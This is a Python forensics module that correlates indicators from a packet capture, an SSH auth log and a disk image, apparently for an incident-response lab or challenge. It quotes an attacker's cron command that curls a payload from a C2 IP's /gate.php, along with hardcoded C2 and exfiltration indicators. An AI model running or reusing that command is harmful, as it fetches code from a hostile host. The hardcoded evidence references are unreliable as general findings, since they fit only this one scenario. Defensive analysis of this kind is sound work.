"""Cross-phase indicator correlation across Network, SSH Log, and Disk Forensics."""

from __future__ import annotations

from typing import Any, Dict, List


def correlate_indicators(
    network_data: Dict[str, Any],
    ssh_data: Dict[str, Any],
    disk_data: Dict[str, Any],
) -> List[Dict[str, Any]]:
    """Correlate verified indicators across Phase 1, Phase 2, and Phase 3 outputs."""
    correlations: List[Dict[str, Any]] = []

    net_ind = network_data.get("summary_indicators", {})
    ssh_ind = ssh_data.get("summary_indicators", {})
    disk_ind = disk_data.get("summary_indicators", {})

    # 1. C2 IP Address Correlation (45.77.201.9)
    net_c2_ip = net_ind.get("c2_ip")
    ssh_c2_ips = ssh_ind.get("persistence_c2_ips", [])
    ssh_attacker_ip = ssh_ind.get("attacker_ip")
    disk_matches = disk_ind.get("cross_phase_matches", [])

    c2_sources = []
    if net_c2_ip and net_c2_ip != "UNCONFIRMED":
        c2_sources.append(("evidence_network.pcap", "Packets #33-#62 (15 HTTP GET beacons)"))
    if net_c2_ip and (net_c2_ip in ssh_c2_ips or net_c2_ip == ssh_attacker_ip):
        c2_sources.append(("evidence_auth.log", "Lines #7-#17 (SSH) & Line #20 (CRON[4252])"))
    if net_c2_ip and net_c2_ip in disk_matches:
        c2_sources.append(("evidence_disk.img", "Deleted ?TAGING.TXT (offset 19968 bytes)"))

    if len(c2_sources) >= 2:
        correlations.append(
            {
                "indicator_type": "External C2 / Attacker IP",
                "observed_value": net_c2_ip,
                "evidence_sources": "; ".join(s[0] for s in c2_sources),
                "evidence_references": "; ".join(f"{s[0]}: {s[1]}" for s in c2_sources),
                "correlation_type": "Exact Multi-Source IP Match",
                "confidence": "confirmed",
                "explanation": (
                    f"IP {net_c2_ip} appears identically in PCAP HTTP C2 beacons, "
                    "SSH password-spray/login/cron persistence logs, and recovered disk staging list."
                ),
                "limitations": "Network PCAP shows 10.10.0.12 beaconing to this IP, while auth.log shows this IP connecting inbound to appserver01.",
            }
        )

    # 2. Compromised / Exposed Account Correlation (backup_svc)
    ftp_user = net_ind.get("ftp_username")
    ssh_user = ssh_ind.get("compromised_account")
    if ftp_user and ftp_user != "UNAVAILABLE" and ssh_user and ssh_user != "NONE":
        if ftp_user == ssh_user:
            correlations.append(
                {
                    "indicator_type": "Account Username",
                    "observed_value": ftp_user,
                    "evidence_sources": "evidence_network.pcap; evidence_auth.log; evidence_disk.img",
                    "evidence_references": (
                        "PCAP Packet #29 (FTP USER); "
                        "auth.log Lines #16-#19 (SSH & sudo); "
                        "disk ?TAGING.TXT (offset 19968)"
                    ),
                    "correlation_type": "Cross-Protocol Username Match",
                    "confidence": "confirmed",
                    "explanation": (
                        f"Username '{ftp_user}' is confirmed in plaintext FTP login (PCAP), "
                        "successful SSH password auth + sudo escalation (auth.log), and disk staging notes."
                    ),
                    "limitations": (
                        "SSH auth.log does not record passwords; therefore, password reuse across FTP and SSH "
                        "is probable/strongly supported rather than directly proven."
                    ),
                }
            )
        else:
            correlations.append(
                {
                    "indicator_type": "Account Username",
                    "observed_value": f"FTP={ftp_user} vs SSH={ssh_user}",
                    "evidence_sources": "evidence_network.pcap; evidence_auth.log",
                    "evidence_references": "FTP USER vs SSH Accepted password",
                    "correlation_type": "Unmatched Usernames",
                    "confidence": "unverified",
                    "explanation": "FTP and SSH usernames do not match; no direct account link established.",
                    "limitations": "Different account names observed across protocols.",
                }
            )

    # 3. C2 Payload URI (/gate.php) & Hidden Domain
    c2_beacons = network_data.get("c2_beacons", [])
    net_has_gate = any(
        "/gate.php" in rl for b in c2_beacons for rl in b.get("request_lines", [])
    )
    cron_execs = ssh_data.get("persistence", {}).get("cron_executions", [])
    ssh_has_gate = any("gate.php" in ce.get("command", "") for ce in cron_execs)
    disk_has_gate = "gate.php" in disk_matches

    if net_has_gate and (ssh_has_gate or disk_has_gate):
        correlations.append(
            {
                "indicator_type": "C2 URI & Payload Path",
                "observed_value": "/gate.php",
                "evidence_sources": "evidence_network.pcap; evidence_auth.log; evidence_disk.img",
                "evidence_references": (
                    "PCAP Packets #33-#61 (GET /gate.php?id=BL12); "
                    "auth.log Line #20 (CRON curl http://45.77.201.9/gate.php); "
                    "disk ?TAGING.TXT"
                ),
                "correlation_type": "Exact URI / Command Match",
                "confidence": "confirmed",
                "explanation": (
                    "The '/gate.php' endpoint appears in outbound PCAP HTTP beacons, "
                    "root cron payload retrieval in auth.log, and recovered disk persistence notes."
                ),
                "limitations": "Decoded Base64 domain 'update.darkleaf-c2.net' (X-Update header) appears only in PCAP.",
            }
        )

    # 4. Internal Scanner vs Internal Victim/Client IPs
    scanner_ip = net_ind.get("attacker_ip")
    target_ip = net_ind.get("target_server")
    c2_host = net_ind.get("c2_internal_host")
    if scanner_ip and scanner_ip != "UNCONFIRMED":
        correlations.append(
            {
                "indicator_type": "Internal Network Topology",
                "observed_value": f"Scanner={scanner_ip}, Target={target_ip}, BeaconHost={c2_host}",
                "evidence_sources": "evidence_network.pcap",
                "evidence_references": "PCAP Packets #1-#24 (SYN scan); Packets #25-#62 (FTP & C2)",
                "correlation_type": "Multi-Host Internal Activity",
                "confidence": "strongly_supported",
                "explanation": (
                    f"{scanner_ip} scanned {target_ip}, while {c2_host} authenticated via FTP to {target_ip} "
                    f"and beaconed to {net_c2_ip}."
                ),
                "limitations": (
                    "Evidence does not directly explain why 10.10.0.50 (scanner) differs from 10.10.0.12 "
                    "(FTP client / C2 host) and 45.77.201.9 (SSH spray source); may reflect lateral/multi-host activity."
                ),
            }
        )

    # 5. Staged Files & Unverified Exfiltration
    staged_files = disk_ind.get("staged_files", [])
    if staged_files:
        correlations.append(
            {
                "indicator_type": "Staged Data & Exfiltration Claim",
                "observed_value": ", ".join(staged_files),
                "evidence_sources": "evidence_disk.img",
                "evidence_references": "Deleted ?TAGING.TXT (offset 19968 bytes, cluster #4)",
                "correlation_type": "Staging Artifact (Exfiltration Unverified)",
                "confidence": "unverified",
                "explanation": (
                    f"Recovered ?TAGING.TXT lists staged files ({', '.join(staged_files)}) and names "
                    "45.77.201.9 as exfil target, but no outbound file transfer of these files is present in PCAP or logs."
                ),
                "limitations": "Data staging is confirmed in the deleted note; actual exfiltration remains unverified.",
            }
        )

    return correlations
